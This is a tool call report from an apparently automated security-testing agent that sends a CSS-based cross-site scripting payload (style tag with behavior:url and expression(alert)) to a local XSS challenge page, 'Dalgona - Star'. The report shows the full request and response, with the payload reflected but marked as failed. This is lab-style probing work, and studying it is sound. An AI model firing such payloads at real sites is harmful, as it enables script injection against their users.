# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: probe_style_behavior_css_injec
- **Call ID**: 3EL5bWJ7W6oBvfr2LpLdqnCe7KB

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: XSS
method: GET
query-params: name=<style>body{behavior:url(xss.htc);color:expression(alert('XSS'))}</style>
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32787/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32787/page)
[info] request packet (289 bytes):
GET /page?name=%3Cstyle%3Ebody%7Bbehavior%3Aurl%28xss.htc%29%3Bcolor%3Aexpression%28alert%28%27XSS%27%29%29%7D%3C%2Fstyle%3E HTTP/1.1
Host: 127.0.0.1:32787
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32787 is open
[info] dns: 406ns, connect: 303.127µs, server: 164.276027ms, total: 165.500912ms
[info] response: HTTP/1.0 200 OK (body size: 973)
[info] request packet [size:289] saved to /home/djx/yakit-projects/temp/http-request-3343990309.txt
[info] response packet [size:1128] saved to /home/djx/yakit-projects/temp/http-response-741933882.txt
[info] response packet (1128 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 28 May 2026 05:11:21 GMT
Content-Length: 973


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss23.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <style>body{behavior:url(xss.htc);color:expression(alert('XSS'))}
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: XSS
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     <style>body{behavior:url(xss.htc);color:expression(alert('XSS'))}
                                                                                      ^~~~  
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
